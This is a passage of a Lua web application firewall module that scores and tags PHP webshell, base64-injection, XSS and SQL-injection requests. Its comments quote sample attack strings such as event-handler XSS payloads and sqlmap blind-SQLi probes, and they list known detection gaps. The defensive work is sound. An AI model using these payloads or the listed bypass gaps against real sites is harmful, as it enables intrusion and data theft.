        if pre:sub(k, k) == "?" then k = k - 1 end
        exempt = pre:sub(k, k) ~= "-"
      elseif op == "::" then
        local k = #pre - 2
        exempt = k >= 1 and pre:sub(k, k):find("^[%w_%)%]}]") ~= nil
      else
        exempt = pre:find("%f[%a_]function[ \t]+$") ~= nil
              or pre:find("%f[%a_]function[ \t]*&[ \t]*$") ~= nil
      end
      if not exempt then
        found = true
        break
      end
      init = j + 1
    end
    callable_memo[name] = found
    return found
  end

  -- Dynamic include / require — matches only when the include's argument
  -- starts with `$` (a variable). This is the malicious-loader shape:
  --   include $tmpfile;          ← matched
  --   include_once $_POST['k'];  ← matched
  --   include(@$cfg);            ← matched
  --   require_once $plugin_path; ← matched
  -- The literal-string forms used by all legitimate code do NOT match:
  --   include 'file.php';        ← skipped
  --   include "/abs/path.php";   ← skipped
  --   include __DIR__."/x.php";  ← skipped (next char is `_`, not `$`)
  --   require_once 'app.php';    ← skipped
  -- This is the FP-mitigation: tightened from a generic
  -- has_include_construct (which matched any argument shape) after the
  -- 2026-05-09 sample-replay audit showed the broader pattern would FP
  -- on common code-snippet plugin saves.
  local function has_dynamic_include(name)
    if s:find("%f[%a_]" .. name .. "%s+@?%$") then return true end
    if s:find("%f[%a_]" .. name .. "%s*%(%s*@?%$") then return true end
    if s:find("@%s*"     .. name .. "%s+@?%$") then return true end
    if s:find("@%s*"     .. name .. "%s*%(%s*@?%$") then return true end
    return false
  end

  if has_php_callable("eval") then score = score + 3 end
  if has_php_callable("assert") then score = score + 3 end
  if has_php_callable("system") then score = score + 3 end
  if has_php_callable("exec") then score = score + 3 end
  if has_php_callable("passthru") then score = score + 3 end
  if has_php_callable("shell_exec") then score = score + 3 end
  if has_php_callable("popen") then score = score + 3 end
  if has_php_callable("proc_open") then score = score + 3 end

  -- Dynamic include / require at +1. Combined with the existing <?php (+2)
  -- and superglobal (+2) signals, the loader-style malware fingerprint
  -- (forms.php / user.php samples from the 2026-05-09 audit, both of which
  -- include a variable that came from $_POST) reaches score 5 — exactly
  -- min_score. Literal-form includes (the WP-bootstrap case and any legit
  -- code-snippet plugin save with `require 'app.php'`) don't match
  -- has_dynamic_include and never contribute to the score, so they
  -- can't push a body over threshold.
  if has_dynamic_include("include")      then score = score + 1 end
  if has_dynamic_include("include_once") then score = score + 1 end
  if has_dynamic_include("require")      then score = score + 1 end
  if has_dynamic_include("require_once") then score = score + 1 end

  -- NOTE: removed in the 2026-05-09 audit follow-up — a bare +1 for
  -- `;` + `<?php` was firing on any multi-statement legit PHP body that
  -- mentioned a superglobal (`<?php $x=$_POST['msg']; echo $x;` scored
  -- 2+2+1=5 → fired with tag RAW_SUPERGLOBAL, an FP on every code-paste
  -- and form-helper plugin save). Score now needs an actual exec-class
  -- callable, a webshell-name marker, OR a dynamic include to cross
  -- threshold — which is the rule's stated intent.

  -- Webshell-name signature: +3 weight, comparable to a single PHP callable.
  -- Combined with the standard <?php (+2) opener it crosses the default
  -- min_score (5); alone (no <?php, no superglobal, no callable) it stays
  -- below threshold so a forum post mentioning "b374k" can't trigger.
  local ws_tag = ws_name_match()
  if ws_tag then score = score + 3 end

  local min_score = tonumber(CFG.php_webshell_min_score) or 5
  if score < min_score then
    return nil
  end

  -- Webshell-name match outranks the generic RAW_* tags because operators
  -- want to know *which* shell hit, not just that something did.
  if ws_tag then return "RAW_WS_" .. ws_tag end

  -- The tags name the call that scored: has_php_callable, never a raw pattern
  -- that would also match a method call (`$svc->system(` + `$_GET` must not
  -- read RAW_SYSTEM_GET when only a global exec( scored).
  local php_open = has(s, "<?php")
  if php_open and has_php_callable("eval")     and has(s, "$_post")    then return "RAW_EVAL_POST" end
  if php_open and has_php_callable("system")   and has(s, "$_get")     then return "RAW_SYSTEM_GET" end
  if php_open and has_php_callable("passthru") and has(s, "$_request") then return "RAW_PASSTHRU_REQUEST" end

  if has_php_callable("eval")       then return "RAW_EVAL" end
  if has_php_callable("assert")     then return "RAW_ASSERT" end
  if has_php_callable("system")     then return "RAW_SYSTEM" end
  if has_php_callable("exec")       then return "RAW_EXEC" end
  if has_php_callable("passthru")   then return "RAW_PASSTHRU" end
  if has_php_callable("shell_exec") then return "RAW_SHELL_EXEC" end
  if has_php_callable("popen")      then return "RAW_POPEN" end
  if has_php_callable("proc_open")  then return "RAW_PROC_OPEN" end

  -- Include/require tags rank below the exec-family ones (an attacker who
  -- has both eval and include in the body is already tagged RAW_EVAL —
  -- which is the more actionable label). The `_once` variants are checked
  -- first so the more-specific tag wins when both forms are present.
  if has_dynamic_include("include_once") then return "RAW_DYN_INCLUDE_ONCE" end
  if has_dynamic_include("require_once") then return "RAW_DYN_REQUIRE_ONCE" end
  if has_dynamic_include("include")      then return "RAW_DYN_INCLUDE" end
  if has_dynamic_include("require")      then return "RAW_DYN_REQUIRE" end

  if has(s, "$_get") or has(s, "$_post") or has(s, "$_request") then
    return "RAW_SUPERGLOBAL"
  end

  return "RAW_SCORING_HIT"
end

function _M.detect_b64_injection(body)
  if not body or body == "" then return nil end
  -- A base64 candidate must be at least 24 chars long; the body must be at least
  -- 25 bytes (the '=' plus 24 chars).  Skip the gmatch loop entirely for short bodies
  -- and bodies that contain no '=' assignment-style separator.
  if #body < 25 then return nil end
  if not body:find("=", 1, true) then return nil end

  -- B64_OBJ_INJECT (PHP object injection) is a LOW-PRIORITY FALLBACK: unlike every
  -- other marker here it fires at a capped `logonly` tier (cfm_waf.lua §33 burn-in),
  -- so it must never SHADOW a higher-tier hostile sibling. This detector returns on
  -- the first match, so returning the object tag eagerly would let an attacker
  -- prepend a serialized-object marker — in this candidate OR an earlier one — to
  -- downgrade a base64'd eval/system/union-select from challenge/block to logonly.
  -- Instead we REMEMBER an object hit and keep scanning; any hostile marker in this
  -- or a later candidate returns immediately and wins. The deferred object tag is
  -- returned only if no hostile marker is found anywhere. Audit F13.
  local deferred_obj = nil

  for candidate in body:gmatch("=([A-Za-z0-9+/]+=*)") do
    if #candidate >= 24 then
      local decoded = ngx.decode_base64(candidate)
      if decoded and #decoded >= 12 then
        local d = string.lower(decoded)

        if has(d, "$_get") or has(d, "$_post") or has(d, "$_cookie")
          or has(d, "$_server") or has(d, "$_session")
          or has(d, "$globals") or has(d, "http_raw_post_data") then
          return "B64_SUPERGLOBAL"
        end

        if has(d, "eval(")               then return "B64_EVAL" end
        if has(d, "assert(")             then return "B64_ASSERT" end
        if has(d, "exec(")               then return "B64_EXEC" end
        if has(d, "system(")             then return "B64_SYSTEM" end
        if has(d, "passthru(")           then return "B64_PASSTHRU" end
        if has(d, "shell_exec(")         then return "B64_SHELL_EXEC" end
        if has(d, "base64_decode(")      then return "B64_B64_DECODE" end
        if has(d, "gzinflate(")          then return "B64_GZINFLATE" end
        if has(d, "move_uploaded_file(") then return "B64_MOVEUPLOAD" end
        if has(d, "fsockopen(")          then return "B64_FSOCKOPEN" end
        if has(d, "curl_exec(")          then return "B64_CURL_EXEC" end
        if has(d, "file_get_contents(")  then return "B64_FILEGET" end

        if has(d, "<?php") or has(d, "<?=") then return "B64_PHP_TAG" end
        if has(d, "<script") then return "B64_XSS_SCRIPT" end
        if has(d, "<iframe") then return "B64_XSS_IFRAME" end
        if has(d, "<object") then return "B64_XSS_OBJECT" end

        if has(d, "union select")       then return "B64_SQLI_UNION" end
        if has(d, "insert into")        then return "B64_SQLI_INSERT" end
        if has(d, "information_schema") then return "B64_SQLI_SCHEMA" end

        -- Lowest priority (deferred — see the fallback note above the loop). PHP
        -- object-injection markers: a serialized object header O:<len>:"Class" or a
        -- custom-serialized C:<len>:"Class" (the unserialize() POP-chain gadget
        -- entry). `d` is lower()ed above, so match o:/c:. The %f[%a] frontier
        -- requires the marker to START a token — a real serialized object sits at
        -- string-start or after a structural delimiter (`;`, `{`) — so a word ending
        -- in o/c like foo:12:"bar" can't false-match. Objects only (not a:<len>:{
        -- arrays): only object unserialize triggers POP chains. (The old %bo%: used
        -- Lua's %b balanced-match by mistake — it asked for a literal '%' delimiter
        -- serialized data never contains, so this sub-rule matched nothing and was
        -- dead. Audit F13.)
        if not deferred_obj and (d:match('%f[%a]o:%d+:"') or d:match('%f[%a]c:%d+:"')) then
          deferred_obj = "B64_OBJ_INJECT"
        end
      end
    end
  end

  return deferred_obj
end

-- ─────────────────────────────────────────────────────────────────────────────
-- CHALLENGE-CLASS DETECTORS
-- ─────────────────────────────────────────────────────────────────────────────

-- Inline event-handler attribute names that carry reflected XSS. Kept as an
-- explicit set (not a generic `on%a+=` match) so benign query params that just
-- happen to start with "on" — onboarding, online, once, onsale, ontime — never
-- match. Curated toward the AUTO-FIRING handlers (fire with no user
-- interaction: load/error/focus+autofocus, CSS animation/transition, SVG SMIL
-- begin/end, <details ontoggle>, popover onbeforetoggle, media autoplay) plus
-- the classic interaction handlers, since those are what reflected-XSS payloads
-- actually use. Add handlers here; the matcher and its cost are unchanged.
local XSS_EVENT_HANDLERS = {
  -- auto-firing (no interaction required)
  onload = true, onerror = true, onfocus = true,
  onanimationstart = true, onanimationend = true, onanimationiteration = true,
  ontransitionstart = true, ontransitionrun = true, ontransitionend = true,
  ontransitioncancel = true,
  ontoggle = true, onbeforetoggle = true,
  onbegin = true, onend = true, onrepeat = true,          -- SVG SMIL animate/set
  onstart = true, onbounce = true, onfinish = true,       -- <marquee> auto-fire
  onpointerrawupdate = true, onpointerenter = true, onpointerover = true,
  onpointerdown = true, onpointerup = true, onpointermove = true,
  onpointerleave = true,
  onscroll = true, onscrollend = true,
  onplay = true, onplaying = true, oncanplay = true, oncanplaythrough = true,
  onended = true, onloadstart = true, onloadeddata = true, onloadedmetadata = true,
  ondurationchange = true, onpageshow = true,
  -- interaction handlers (classic reflected-XSS vectors)
  onmouseover = true, onmouseenter = true, onmouseleave = true,
  onmousemove = true, onmousedown = true, onmouseup = true, onmouseout = true,
  onclick = true, ondblclick = true, onauxclick = true, oncontextmenu = true,
  onwheel = true, onkeydown = true, onkeyup = true, onkeypress = true,
  oninput = true, onchange = true, onblur = true, onsubmit = true,
}

function _M.detect_xss(uri, args, _s)
  -- A data: URI in the request PATH is a client artifact (an inline data: URI a
  -- browser/crawler resolved as a relative url): it 404s and is never reflected,
  -- so its inline JavaScript (e.g. `el.onload = fn`, `.prototype`, a base64 font)
  -- must not read as reflected XSS. This false-positived rule 302 on
  -- facebookexternalhit crawling a `data:text/javascript,…` counter script on
  -- mobian.eu (breaking that site's Facebook link previews). Scoped to the PATH,
  -- so a real `?x=data:text/html,<script>` in the QUERY STRING still fires below.
  if uri_is_data_uri_path(uri) then return false end
  local s = _s or scan_str(uri, args)

  if has(s, "<script")      or has(s, "%3cscript") then return true end
  -- javascript: in attribute-value position only. Bots that follow
  -- <a href="javascript:void(0)"> anchor hrefs hit URIs that literally
  -- start with /javascript: — those are not XSS injections, skip them.
  if has(s, "=javascript:")   then return true end
  if has(s, "=\"javascript:") then return true end
  if has(s, "='javascript:")  then return true end

  -- Event-handler attributes, e.g. `<svg onload=alert(1)>`. One frontier
  -- gmatch pass captures each `on<word>` that is followed by optional
  -- whitespace and `=`, then checks it against XSS_EVENT_HANDLERS:
  --   * `%f[%w]` anchors on a non-word boundary, so an `on…=` embedded in a
  --     longer identifier is not flagged. WPML's `?ateJobCreationError=101`
  --     carries "onerror=" inside "creationError=" — mid-word, no frontier,
  --     so it never matches. Real reflected XSS always has a delimiter
  --     (space, quote, `<`, `=`, `&`, `;`, `/`) before the handler name.
  --   * `%s*=` tolerates whitespace before the `=` — HTML attribute parsers
  --     accept `onload =` / `onload\t=`, which the old `onload=` literal
  --     missed entirely (audit F33).
  --   * the set membership means only real handler names fire, so benign
  --     `on…=` params (onboarding=, online=) are captured but rejected.
  for handler in s:gmatch("%f[%w](on%a+)%s*=") do
    if XSS_EVENT_HANDLERS[handler] then return true end
  end

  return false
end

-- XSS in a POST body (rule 330, challenge_v2 since 2026-12-27). Rule 302 reads the path and the
-- query only, so a stored-XSS payload posted in a form field passed unseen:
-- LHC's chat-start email field took `x" onmouseover="alert(document.domain)"
-- data-x="` on 2026-10-22 and ran in the operator's browser. Explicit markup
-- only, on the decoded body (s: get_norm_body, lowercase). cfm.waf.log never
-- carries the body, so the tag is the only description of a hit:
--   TAG_HANDLER    a tag carrying an event handler (`<img src=x onerror=`,
--                  `<svg/onload=`, `<a href="x" onclick=`): `<` + a letter,
--                  then within the tag (no `<` / `>`) a blank, `+`, `/` or
--                  quote before the handler. Checked first, so markup with a
--                  quoted attribute before its handler is not called a
--                  breakout;
--   ATTR_BREAKOUT  no tag: a quote, then the handler (`x" onmouseover=`), or a
--                  blank right after the quote, a few attributes and the
--                  handler (`x" autofocus onfocus=`), never across a line or
--                  another quote. The blank keeps out prose: a JSON value
--                  ("set onclick=x"), an apostrophe (it's … onchange =), a
--                  multipart part header's closing quote;
--   SCRIPT_TAG     `<script` followed by a blank, `+`, `>` or `/`;
-- No `javascript:` tag: in its first 48 h on seven nodes (2026-10-22..24) it
-- was 2 826 of 2 831 hits and caught no attack — TranslatePress (trp-ajax.php)
-- and PixelYourSite post the page's own `href="javascript:void(0)"` links.
-- The LHC-style breakout (`x" onmouseover=`) is ATTR_BREAKOUT's.
-- The handler set is 302's plus handlers that fire without a click
-- (XSS_BODY_EXTRA_HANDLERS). The three loops run only
-- when the body holds an `on<word>=` at all.
-- Returns the tag or nil.
local XSS_BODY_EXTRA_HANDLERS = {
  onfocusin = true, onresize = true, onbeforeunload = true, onunload = true,
  onpagehide = true, onhashchange = true, onmessage = true, onpopstate = true,
  onanimationcancel = true, oncontentvisibilityautostatechange = true,
  onpointercancel = true, onselect = true, onpaste = true, ontouchstart = true,
  oninvalid = true,
}
local function xss_body_handler(h)
  return XSS_EVENT_HANDLERS[h] or XSS_BODY_EXTRA_HANDLERS[h]
end

function _M.detect_xss_body(s)
  if not s or s == "" then return nil end
  -- Does an `on<word>=` stand in it? Each word is read once.
  local named = false
  for word in s:gmatch("%f[%a](%a+)[%s+]*=") do
    if word:find("on%a") then named = true; break end
  end
  if named then
    -- Linear: a start is `<` + a letter, or a quote, and every run stops at
    -- the next angle bracket (or quote / line).
    for handler in s:gmatch("<%a[^<>]-[%s+/\"'](on%a+)[%s+]*=") do
      if xss_body_handler(handler) then return "TAG_HANDLER" end
    end
    for handler in s:gmatch("[\"'`][%s+/]*(on%a+)[%s+]*=") do
      if xss_body_handler(handler) then return "ATTR_BREAKOUT" end
    end
    for handler in s:gmatch("[\"'`][%s+/][^\"'`<>=\r\n]-[%s+/](on%a+)[%s+]*=") do
      if xss_body_handler(handler) then return "ATTR_BREAKOUT" end
    end
  end
  if s:find("<script[%s>/+]") then return "SCRIPT_TAG" end
  return nil
end

-- xss_body_admin_request: a request rule 330 leaves alone — a logged-in
-- WordPress user (wordpress_logged_in_ cookie: the block / classic editor,
-- Elementor and the other page builders save markup through admin-ajax and
-- the REST API with it), a request carrying Authorization (REST / API
-- clients: application passwords, WooCommerce keys, site managers; also any
-- form behind HTTP basic auth), WordPress's admin pages except admin-ajax.php
-- and admin-post.php (anonymous front-end forms post there too), Joomla's
-- /administrator/, Live Helper Chat's operator area /site_admin/, and a
-- cPanel session path (/cpsess<N>/: File Manager saving a user's .html) on a
-- cpanel./whm./webmail. proxy host only (cfm_panel_hosts.is_proxy_panel_host).
-- Not on any host, as the malpath matchers skip it: a body rule's request
-- still reaches the app (WordPress boots for POST /cpsess1/x and its plugins
-- read $_POST), so a host-free skip would let a payload go unlogged. Not
-- gated on proxy_hosts_reach_panel either: the File Manager hit came from a
-- node where that gate is off. The module missing (upgrade lag): no skip.
local xss_panel_hosts
local function xss_is_panel_host(host)
  if xss_panel_hosts == nil then
    local ok, m = pcall(require, "cfm_panel_hosts")
    xss_panel_hosts = (ok and type(m) == "table" and m.is_proxy_panel_host) and m or false
  end
  return xss_panel_hosts and xss_panel_hosts.is_proxy_panel_host(host) or false
end

function _M.xss_body_admin_request(uri, cookie, headers, host)
  if has(lower(cookie or ""), "wordpress_logged_in_") then return true end
  if headers and (headers["authorization"] or headers["Authorization"]) then return true end
  local u = lower(uri or "")
  if has(u, "/wp-admin/") and not has(u, "/wp-admin/admin-ajax.php")
     and not has(u, "/wp-admin/admin-post.php") then return true end
  if has(u, "/administrator/") then return true end
  if has(u, "/site_admin/") then return true end
  if u:find("^/cpsess%d+/") and xss_is_panel_host(host) then return true end
  return false
end

-- sqlmap-class blind-SQLi primitives, split into two confidence tiers.
--
-- SQLI_BLIND_TOKENS: DBMS-unique time-based primitives that do NOT collide
-- with any ordinary word or method name, so they are safe at `challenge`
-- (rule 301, WAF_SQLI). "waitfor delay" never matches the English "wait
-- for" (no space in the token); pg_sleep / dbms_* / now()=sysdate() /
-- rlike / the select(sleep( structural forms are SQL-only.
local SQLI_BLIND_TOKENS = {
  -- MSSQL (time-based)
  "waitfor delay", "waitfor time",
  -- PostgreSQL (time-based)
  "pg_sleep",
  -- Oracle (time-based / heavy query)
  "dbms_pipe.receive_message", "dbms_lock.sleep",
  -- MySQL (time-based, SQL-anchored)
  "now()=sysdate()", "rlike sleep(", "select sleep(", "select(sleep(",
  -- MySQL error-based (exp + bitwise NOT; rare in normal code)
  "exp(~",
}

-- SQLI_LEXICAL_TOKENS: real SQLi primitives that ALSO collide
-- case-insensitively with legitimate code/content, so they ride a SEPARATE
-- rule (309, WAF_SQLI_LEXICAL) kept at `logonly` — observed, never
-- challenged — until the WAF FP review (docs/waf.md) clears them:
--   benchmark(      — the word "benchmark(" in perf/dev content
--   extractvalue(   — camelCase extractValue( in XML parsers / JS / Java
--   updatexml(      — camelCase updateXml( / updateXML(
--   floor(rand(     — valid PHP floor(rand(...))
--   randomblob(     — JS randomBlob(
--   or sleep( / and sleep( / ,sleep( / (sleep(  — shell/code prose and
--                     minified/nested calls ("x or sleep(3)")
local SQLI_LEXICAL_TOKENS = {
  "benchmark(", "extractvalue(", "updatexml(", "floor(rand(", "randomblob(",
  "or sleep(", "and sleep(", ",sleep(", "(sleep(",
}

-- sqli_scan_strings(s) returns (sc, scw): the comment-stripped scan string and
-- a copy with runs of '+'/whitespace collapsed to a single space (so a
-- form-urlencoded space arriving as '+' or '%20' still matches the spaced
-- tokens). The three SQLi detectors below take this (sc, scw) pair directly so
-- the engine can compute it ONCE per scan surface (get_sqli_ua/get_sqli_ab,
-- memoized) instead of each rule recomputing strip_sql_comments + the collapse
-- on the same string — audit F30b. Exported for the engine's memoized getters.
-- `query` = true for the path+query surface: its strip also reads each
-- parameter alone and keeps `/*!…*/` content (util.strip_sql_comments_query);
-- the args+body surface keeps the plain strip (see there why).
local function sqli_scan_strings(s, query)
  local sc = (query and util and util.strip_sql_comments_query or strip_sql_comments)(s or "")
  return sc, (sc:gsub("[+%s]+", " "))
end
_M.sqli_scan_strings = sqli_scan_strings

function _M.detect_sqli(sc, scw)
  -- sc = comment-stripped scan string (catches UN/**/ION SE/**/LECT bypass);
  -- scw = its '+'/whitespace-collapsed copy. Both are precomputed by the engine
  -- (double URL-decode already applied upstream by normalize()/scan_str()).

  -- Space-bearing tautology tokens are matched against `scw` (runs of
  -- '+'/whitespace collapsed to one space), NOT `sc`. A form/query space
  -- arrives as '+', and PHP (parse_str/$_GET/$_POST) et al. decode '+'
  -- ->space before the SQL runs, so the backend sees `union select` while
  -- `sc` (which preserves '+') still reads `union+select`. Checking these
  -- against `sc` let `1+union+select+…`, `1+or+1=1`, `'+or+'1'='1` evade
  -- rule 301 (block) even though the `%20`/space forms were caught — a
  -- first-try bypass. `scw` also folds double separators
  -- (`union%20%20select`, `union++select`) that a single-space substring
  -- test on `sc` misses. The `%`-encoded fallbacks stay on `sc` for the
  -- rare partial-decode case; `information_schema` has no separator so the
  -- two strings are equivalent for it.
  -- UNION SELECT: matched on scw (so `union+select` / `union%20%20select`
  -- collapse to `union select`) BUT gated on a value-terminator right before
  -- `union` — a digit, quote, or close-paren — or string start. Real UNION
  -- injection breaks out of an existing value first, and the common form
  -- `?id=1+union+select+…` lands the terminator as the trailing DIGIT of the
  -- value (`1 union`), not the `=`. Legit English keeps "union" as a NOUN
  -- after a word (`credit union select account`, `trade union selection`,
  -- `reunion selected`), which must NOT hit this BLOCK rule — a bare
  -- `has(scw,"union select")` would 403 them, because the '+'→space collapse
  -- turns the signature into a plain two-word substring (the '+' form the
  -- block-tier FP burn-in never saw, since pre-fix '+' wasn't collapsed).
  --
  -- Deliberately EXCLUDED from the terminator class, all to avoid real FPs
  -- where the collapse would otherwise create `<sep> union select<word>`:
  --   `=` — `?q=union+select+board` ("Union Select Board" municipal search,
  --         `?q=union+selectmen`) begins the value with the noun "union";
  --         the bare-value `?id=union+select` injection (no leading digit) is
  --         the rare form and is given up here rather than block those.
  --   `/` `,` — legit paths (`/union+selected+news`) and CSV values
  --         (`a,union+select,b`); negligible UNION-injection signal.
  -- Known residual GAPS (pre-existing, NOT closed here — they need the
  -- keyword/separator-tolerant rewrite tracked in docs/roadmaps, with its own
  -- FP burn-in per CLAUDE.md §6): `union all select`, `union distinct select`,
  -- `union(select`, and `union/**/select` (strip_sql_comments collapses the
  -- last to `unionselect`). This fix closes only the '+'-encoding bypass of
  -- the existing adjacent-`union select` signature.
  -- A SQL literal/keyword operand also breaks out of an unquoted value with
  -- NO digit/quote/paren before `union`: `?id=null union select`,
  -- `?enabled=true union select`, `1 is null union select`. `null`/`true`/
  -- `false` are complete valid operands, so the UNION executes; they end in a
  -- letter, so the char-class gate above misses them — match them explicitly.
  -- (The pre-fix plain-substring check caught these; dropping them would
  -- REGRESS vs the shipped rule. `true union select` / `null union select` as
  -- legit prose is SQL-speak, not natural language — negligible FP.)
  if scw:find("[%d'\"%)] ?union select")
     or scw:find("null ?union select")
     or scw:find("true ?union select")
     or scw:find("false ?union select")
     or scw:sub(1, 12) == "union select" then
    return true
  end
  if has(sc,  "union%20select")     then return true end
  if has(sc,  "information_schema") then return true end
  -- `' or '1'='1` needs quotes and ` or 1=1` keeps its leading space (so
  -- "operator 1=1" / "for 1=1" don't hit) — both stay FP-safe on scw, where
  -- the '+' form (`1+or+1=1`) now collapses to the space form we match.
  if has(scw, " or 1=1")            then return true end
  if has(sc,  " or%201=1")          then return true end
  if has(scw, "' or '1'='1")       then return true end
  if has(sc,  "%27%20or%20%271%27%3d%271") then return true end

  -- DBMS-unique time-based blind family (sqlmap).
  for i = 1, #SQLI_BLIND_TOKENS do
    if has(scw, SQLI_BLIND_TOKENS[i]) then return true end
  end

  -- sqlmap boolean-blind arithmetic inference tail, e.g.
  -- "-1 OR 2+481-481-1=0+0+0+1". The "=0+0+0+1" constant is stable across
  -- the randomised operands; keep '+' literal so it matches `sc`.
  if has(sc, "=0+0+0+1") then return true end

  return false
end

-- detect_sqli_probe: probe shapes seen passing on the fleet, rule 301, for the
-- PATH + QUERY surface only (2026-11-18, 8 nodes x 8 days of access logs:
-- attack traffic only, no legitimate request matched; docs/waf.md "SQLi
-- gaps, 2026-11-18"). Not run on the body: these were measured on queries,
-- and a body carries SQL consoles (Adminer) and code snippets.
--   ' order by 3--     the column-count probe that precedes a UNION; the
--                      closing comment (`--` reads ` --` after the query
--                      strip, or `#`) is what makes it SQL, not a sort
--                      parameter.
--   procedure analyse( MySQL's error-based probe, usually wrapped in
--                      /*!NNNNN…*/ (the query strip keeps that content); the
--                      fleet read measured the wrapped form, so the bare
--                      token is gated on a value break like the others.
--   and 'x'='x         the same-word tautology, either quote, after a value
--                      break: `') and ('x'='x`, `" and "a"="a`.
--   1 and 1=1          the boolean probe, after a value break (digit,
--                      quote, paren), ending its parameter or followed by
--                      SQL punctuation (a quote, paren, `;`, a comment):
--                      `1 and 1=1 is a basic operation` is prose (a
--                      BlazeHTTP white sample).
--   utl_inaddr.get_host_address(  Oracle's out-of-band / error-based probe.
function _M.detect_sqli_probe(sc, scw)
  -- each pattern runs only once a plain find has seen its keyword: most
  -- queries hold none of them, and the plain finds cost a fraction of the
  -- patterns (the result is the same)
  if has(scw, "order by") then
    if scw:find("[%d'\"%)] ?order by %d+ ?%-%-")
       or scw:find("[%d'\"%)] ?order by %d+ ?#") then
      return true
    end
  end
  if has(scw, "procedure analyse") and scw:find("[%d'\"%)] ?procedure analyse ?%(") then
    return true
  end
  if has(scw, "and 1=1") then
    if scw:find("[%d'\"%)] and 1=1 ?[&#'\";%)%-]")
       or scw:find("[%d'\"%)] and 1=1 ?$") then
      return true
    end
  end
  if has(scw, "=") and scw:find("['\"]") then
    if (has(scw, "and") and scw:find("[%d'\"%)] ?and ?%(? ?(['\"])([%w_]+)%1 ?= ?%1%2%f[^%w_]"))
       or (has(scw, "or") and scw:find("[%d'\"%)] ?or ?%(? ?(['\"])([%w_]+)%1 ?= ?%1%2%f[^%w_]")) then
      return true
    end
  end
  if has(scw, "utl_inaddr.get_host_address(") then return true end
  return false
end

-- detect_sqli_blind_lexical matches the word/method-colliding blind tokens
-- (SQLI_LEXICAL_TOKENS). Wired to rule 309 at `logonly` so it cannot break
-- a legitimate app (XML parser / updater / custom script) during the trial.
function _M.detect_sqli_blind_lexical(sc, scw)
  for i = 1, #SQLI_LEXICAL_TOKENS do
    if has(scw, SQLI_LEXICAL_TOKENS[i]) then return true end
  end
  return false
end

-- union_mid_hit: is there `union<mid>select` in a VALUE-BREAK context on scw?
-- `mid` is a Lua-pattern fragment for what sits between union and select — the
-- SAME value-terminator guard as detect_sqli's `union select` (a digit / quote /
-- close-paren, or a null/true/false operand, right before `union`) so a legit
-- noun phrase ("credit union all selected") is not matched. No string-start
-- branch here: like rule 301's final form, a bare value-leading `union` (only a
-- `=` before it) is deliberately given up to avoid FPs, and the scan string is
-- uri.."?"..args so `union` never sits at position 1 in practice.
local function union_mid_hit(scw, mid)
  local body = "union" .. mid .. "select"
  return scw:find("[%d'\"%)] ?" .. body) ~= nil
      or scw:find("null ?" .. body) ~= nil
      or scw:find("true ?" .. body) ~= nil
      or scw:find("false ?" .. body) ~= nil
end

-- detect_sqli_union_variant matches UNION-based injection whose UNION and SELECT
-- are separated by an obfuscation that the adjacent-`union select` signature
-- (detect_sqli, rule 301) misses:
--   * a keyword — `union all select` / `union distinct select`;
--   * a parenthesis — `union(select`;
--   * an inline comment — `union/**/select`, which strip_sql_comments collapses
--     to `unionselect` (the comment removes the very space the 301 signature
--     needs); the same collapse applied to the keyword form yields
--     `unionallselect` / `uniondistinctselect` (`union/**/all/**/select`).
-- `UNION ALL SELECT` in particular is at least as common as plain UNION SELECT.
-- Gated on the same value-terminator guard as rule 301 (see union_mid_hit), and
-- ridden on a SEPARATE rule at `logonly` for a real-traffic burn-in before any
-- promotion to challenge/block (CLAUDE.md §6; docs/waf.md). Returns true/false.
function _M.detect_sqli_union_variant(sc, scw)
  -- Literal prefilter: every union_mid_hit target is `union<mid>select`, so the
  -- literal `union` is a NECESSARY substring of scw for any hit. Bail before the
  -- six (×4-alternation = 24) unanchored pattern scans when it is absent — the
  -- overwhelming clean-traffic case. Behaviour-identical (all paths still need
  -- `union`); this is the single most expensive SQLi detector on clean GETs.
  if not has(scw, "union") then return false end
  if union_mid_hit(scw, " all ")      then return true end
  if union_mid_hit(scw, " distinct ") then return true end
  if union_mid_hit(scw, "%(")         then return true end -- union(select
  if union_mid_hit(scw, "")           then return true end -- unionselect (union/**/select collapsed)
  if union_mid_hit(scw, "all")        then return true end -- unionallselect (union/**/all/**/select)
  if union_mid_hit(scw, "distinct")   then return true end -- uniondistinctselect (comment-collapsed)
  return false
end

do -- own scope: the main chunk is at LuaJIT's 200-local limit
-- detect_sqli_shape (rule 334, challenge_v2): sqlmap / scanner shapes that reached
-- the origin past 301 / 309 / 319, measured on the fleet's access logs
-- (2026-12-21, 8 nodes, every kept rotation, path + query): 9 597 matches,
-- 231 of them passed to the origin, and every one was an attack (sqlmap from
-- the Greek residential-proxy pool, PhpRegexScanner/1.0); no legitimate
-- request matched. docs/waf.md "SQLi shapes past the value-break guard".
-- Path + query only (the body carries SQL consoles and code snippets).
--   UNION_OPERAND   `<value> union [all|distinct] select <operand>` where the
--                   select list opens with a SQL operand (null, a quoted
--                   string, a number, 0x…, @@var or a call) closed by `,`,
--                   `)`, `&`, `#`, `--` or the end. 301 / 319 need a digit,
--                   quote or paren right before `union`, so sqlmap's
--                   `viewCat UNION ALL SELECT NULL,'x'-- ` (a value ending
--                   in a letter) and `xxl+union+all+select+exp(1),…` passed.
--                   The operand is what keeps prose out: "credit union all
--                   selected", "union select board" open no SQL operand.
--   CHR_CONCAT      `chr(113)||chr(106)` / `char(113)+char(118)`: sqlmap's
--                   PostgreSQL / Oracle / MSSQL marker concatenation.
--   EXEC_COMMENT    a MySQL executable comment `/*!50000…` in the query
--                   (`/*!50000extractvalue*/`): the query strip keeps its
--                   content, but the `/**4**/` comments around it still hid
--                   `extractvalue(` from 309.
--   NUM_TAUTOLOGY   `and (261465987=261465987` / `or 6520=6520`: the same
--                   number of 3+ digits on both sides.
--   ORDER_BY_DASH   `order by 1-- -`: sqlmap's column count with its `-- -`
--                   comment, after any value (301's probe needs a value break).
-- raw = the path + query scan string (decoded, lowercased, '+' kept);
-- scw = its comment-stripped, '+'/whitespace-collapsed SQLi copy.
local function sql_operand_closes(s, q)
  local e = s:match("^null()", q)
         or s:match("^'[^'&]*'()", q)
         or s:match('^"[^"&]*"()', q)
         or s:match("^%-?%d+()", q)
         or s:match("^0x%x+()", q)
         or s:match("^@@[%a_]+()", q)
         or s:match("^[%a_][%w_]* ?%([^()&]*%)()", q)
  if not e then return false end
  e = s:match("^ ?()", e)
  local c = s:sub(e, e)
  return c == "" or c == "," or c == ")" or c == "&" or c == "#"
      or s:sub(e, e + 1) == "--"
end

-- At most UNION_SHAPE_MAX `union`s are read: each reads ahead to its `&`, so
-- a query of thousands of `union select '` with no closing quote would
